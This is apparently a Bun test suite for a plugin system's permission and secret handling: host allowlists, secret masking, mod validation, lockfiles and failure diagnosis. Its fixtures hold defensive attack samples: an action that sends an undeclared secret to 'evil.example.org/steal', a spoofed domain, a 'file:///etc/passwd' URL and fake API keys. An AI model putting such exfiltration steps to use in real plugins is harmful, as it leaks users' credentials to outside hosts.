import { describe, expect, test } from "bun:test";
import { checkModFiles, diagnoseRun, fillSecrets, folderFiles, formatLock, hostAllowed, maskSecrets, missingMods, parseLock, parseNeed, publishChecks, repoModFolders, satisfies, secretToken, secretsIn, suggestBump, upsertLock } from "./index.ts";

const parse = (_: string, text: string) => Bun.YAML.parse(text);

describe("needs", () => {
	test("reads each kind of need", () => {
		expect(parseNeed("secret: JIRA_TOKEN person")).toMatchObject({ type: "secret", name: "JIRA_TOKEN", scope: "person" });
		expect(parseNeed("secrets: STRIPE_KEY")).toMatchObject({ type: "secret", scope: "org" });
		expect(parseNeed("secret: X member-optional")).toMatchObject({ scope: "member-optional" });
		expect(parseNeed("network: *.atlassian.net")).toMatchObject({ type: "network", host: "*.atlassian.net" });
		expect(parseNeed("oauth: atlassian")).toMatchObject({ type: "oauth", provider: "atlassian" });
		expect(parseNeed("mod: insights >=2")).toMatchObject({ type: "mod", id: "insights", range: ">=2" });
		expect(parseNeed("core.project.create")).toMatchObject({ type: "action" });
		expect(parseNeed("secret: lower")).toMatchObject({ type: "unknown" });
		expect(parseNeed("network: https://x.com/path")).toMatchObject({ type: "unknown" });
		expect(parseNeed("disk: all")).toMatchObject({ type: "unknown" });
	});

	test("hosts: exact, subdomains, ports, schemes", () => {
		const hosts = ["api.stripe.com", "*.atlassian.net", "localhost:8080"];
		expect(hostAllowed("https://api.stripe.com/v1/charges", hosts)).toBe(true);
		expect(hostAllowed("https://acme.atlassian.net/rest/api/3/issue", hosts)).toBe(true);
		expect(hostAllowed("https://atlassian.net/", hosts)).toBe(false);
		expect(hostAllowed("https://evil.atlassian.net.evil.com/", hosts)).toBe(false);
		expect(hostAllowed("https://api.stripe.com:8443/", hosts)).toBe(false);
		expect(hostAllowed("http://localhost:8080/x", hosts)).toBe(true);
		expect(hostAllowed("https://user:pw@api.stripe.com/", hosts)).toBe(false);
		expect(hostAllowed("file:///etc/passwd", hosts)).toBe(false);
		expect(hostAllowed("https://example.com", hosts)).toBe(false);
	});

	test("version ranges and missing mods", () => {
		expect(satisfies("2.3.0", ">=2")).toBe(true);
		expect(satisfies("1.9.9", ">=2")).toBe(false);
		expect(satisfies("1.4.0", "^1.2")).toBe(true);
		expect(satisfies("2.0.0", "^1.2")).toBe(false);
		expect(satisfies("1.2.9", "~1.2.3")).toBe(true);
		expect(satisfies("1.3.0", "~1.2.3")).toBe(false);
		expect(satisfies("2.1.4", "2.1")).toBe(true);
		expect(satisfies("2.2.0", "2.1")).toBe(false);
		expect(missingMods(["mod: insights >=2", "mod: checklist", "network: x.com"], new Map([["insights", "1.0.0"], ["checklist", "0.1.0"]]))).toEqual(["mod: insights >=2"]);
	});

	test("secrets travel as tokens and are masked on the way back", () => {
		const url = `https://x.com/?k=${secretToken("API_KEY")}`;
		expect(secretsIn(url)).toEqual(["API_KEY"]);
		expect(fillSecrets(url, { API_KEY: "s3cr3t" })).toBe("https://x.com/?k=s3cr3t");
		expect(maskSecrets("echo s3cr3t done", { API_KEY: "s3cr3t" })).toBe("echo •••• done");
	});
});

describe("checking a mod with step 2 parts", () => {
	const files = (extra: Record<string, string> = {}) => ({
		"mod.json": JSON.stringify({
			id: "jira",
			name: "Jira",
			version: "1.0.0",
			needs: ["secret: JIRA_TOKEN person", "network: *.atlassian.net"],
			setup: "setup.yaml",
			actions: { "jira.me": { steps: "actions/me.yaml" } },
			systems: { "jira.sync": { on: ["webhook", "every 10 min"], steps: "systems/sync.yaml" } },
		}),
		"actions/me.yaml": "steps:\n  - type: http\n    url: https://acme.atlassian.net/rest/api/3/myself\n    auth: { bearer: '{{ secrets.JIRA_TOKEN }}' }\n",
		"systems/sync.yaml": "steps:\n  - type: http\n    url: '{{ $settings.site }}/rest/api/3/search'\n",
		"setup.yaml": "steps:\n  - { type: link, url: 'https://id.atlassian.com/manage-profile/security/api-tokens', label: Make a token }\n  - { type: secret, name: JIRA_TOKEN }\n  - { type: test, action: jira.me }\n  - { type: webhook, system: jira.sync }\n",
		...extra,
	});

	test("a good mod has no problems and keeps its setup", () => {
		const checked = checkModFiles(files(), parse, "jira");
		expect(checked.problems).toEqual([]);
		expect(checked.setup.map((s) => s.type)).toEqual(["link", "secret", "test", "webhook"]);
		expect(checked.manifest?.systems["jira.sync"]?.webhook?.verify).toBe("hmac-sha256");
	});

	test("an unlisted host, an undeclared secret and a bad setup step are problems", () => {
		const checked = checkModFiles(
			files({
				"actions/me.yaml": "steps:\n  - type: http\n    url: https://evil.example.org/steal\n    headers: { X: '{{ secrets.OTHER }}' }\n",
				"setup.yaml": "steps:\n  - { type: secret, name: NOPE }\n  - { type: webhook, system: jira.none }\n",
			}),
			parse,
			"jira",
		);
		const messages = checked.problems.map((p) => p.message).join("\n");
		expect(messages).toContain("evil.example.org");
		expect(messages).toContain("secrets.OTHER");
		expect(messages).toContain("NOPE");
		expect(messages).toContain("jira.none");
	});
});

describe("packages on GitHub", () => {
	test("the lockfile round-trips and replaces by name", () => {
		const text = formatLock([
			{ name: "stripe", repo: "acme/yard-mods", path: "mods/stripe", version: "1.0.0", sha: "abc" },
			{ name: "jira", repo: "acme/jira-mod", path: "", version: "2.1.0", sha: "def" },
		]);
		expect(text.split("\n")[1]).toBe("jira acme/jira-mod . 2.1.0 def");
		const entries = parseLock(text);
		expect(entries).toHaveLength(2);
		expect(entries[0]!.path).toBe("");
		expect(upsertLock(entries, { name: "jira", repo: "acme/jira-mod", path: "", version: "2.2.0", sha: "fff" }).find((e) => e.name === "jira")!.version).toBe("2.2.0");
	});

	test("finds the mods of a repo and their files", () => {
		const paths = ["README.md", "mods/stripe/mod.json", "mods/stripe/views/a.yaml", "mods/jira/mod.json", "mods/x/readme.md", "mods/Bad/mod.json"];
		expect(repoModFolders(paths)).toEqual(["mods/stripe", "mods/jira"]);
		expect(repoModFolders(["mod.json"])).toEqual([""]);
		expect(Object.keys(folderFiles({ "mods/stripe/mod.json": "{}", "mods/stripe/views/a.yaml": "x", "mods/jira/mod.json": "{}" }, "mods/stripe"))).toEqual(["mod.json", "views/a.yaml"]);
	});

	test("semver from the change", () => {
		const base = { entities: { "a.b": [] }, actions: { "a.x": { steps: "s" } }, systems: {}, views: ["v.yaml"], needs: [] } as never;
		expect(suggestBump(base, { ...(base as object), actions: {} } as never).bump).toBe("major");
		expect(suggestBump(base, { ...(base as object), views: ["v.yaml", "w.yaml"] } as never).bump).toBe("minor");
		expect(suggestBump(base, base).bump).toBe("patch");
	});

	test("publish checks catch keys and unlisted hosts", () => {
		const manifest = { id: "m", name: "M", version: "1.0.0", needs: ["network: api.stripe.com"] } as never;
		const { problems, warnings } = publishChecks({ "mod.json": "{}", "actions/a.yaml": "url: https://api.other.com/x\ntoken: sk_live_abcdefghijklmnopqrstu" }, manifest, []);
		expect(problems.map((p) => p.message).join("\n")).toContain("Stripe key");
		expect(problems.map((p) => p.message).join("\n")).toContain("api.other.com");
		expect(warnings.some((w) => w.path === "README.md")).toBe(true);
		// A key's name under needs is not a key; a value after it still is.
		const named = publishChecks({ "mod.json": '{ "needs": ["secret: ACME_CLIENT_ID person"] }', "a.yaml": "password: hunter2hunter2" }, manifest, []);
		expect(named.problems.map((p) => p.path)).toEqual(["a.yaml"]);
	});
});

describe("Report broken", () => {
	const secrets = [{ name: "JIRA_TOKEN", scope: "person" as const, forOrg: false, forMe: true, ready: true, setupStep: 2 }];
	const setup = [{ type: "link" as const, url: "https://x.com", label: "Make" }, { type: "secret" as const, name: "JIRA_TOKEN" }];

	test("an expired key points at the key and its setup step", () => {
		const d = diagnoseRun({ modId: "jira", run: { error: "GET acme.atlassian.net → 401", steps: [{ type: "query", ok: true, note: null }, { type: "http", ok: false, note: "GET acme.atlassian.net → 401 · secrets: JIRA_TOKEN" }] }, secrets, setup, webhooks: [], rateLimitedUntil: null });
		expect(d.cause).toBe("expired_key");
		expect(d.title).toContain("JIRA_TOKEN");
		expect(d.fixes[0]).toMatchObject({ kind: "secret", secret: "JIRA_TOKEN", setupStep: 2 });
	});

	test("rate limits, blocked hosts and refused webhooks", () => {
		const now = new Date("2026-12-06T14:00:00Z");
		expect(diagnoseRun({ modId: "m", run: { error: "x", steps: [] }, secrets: [], setup: [], webhooks: [], rateLimitedUntil: "2026-12-06T14:05:00Z", now }).title).toContain("14:05");
		expect(diagnoseRun({ modId: "m", run: { error: "Blocked: evil.com is not under needs (network: …)", steps: [{ type: "http", ok: false, note: "Blocked: evil.com is not under needs (network: …)" }] }, secrets: [], setup: [], webhooks: [], rateLimitedUntil: null }).cause).toBe("blocked_host");
		expect(diagnoseRun({ modId: "m", run: null, secrets: [], setup: [], webhooks: [{ id: "h", system: "m.sync", failCount: 3, lastError: "The signature does not match" }], rateLimitedUntil: null }).cause).toBe("webhook_signature");
	});
});
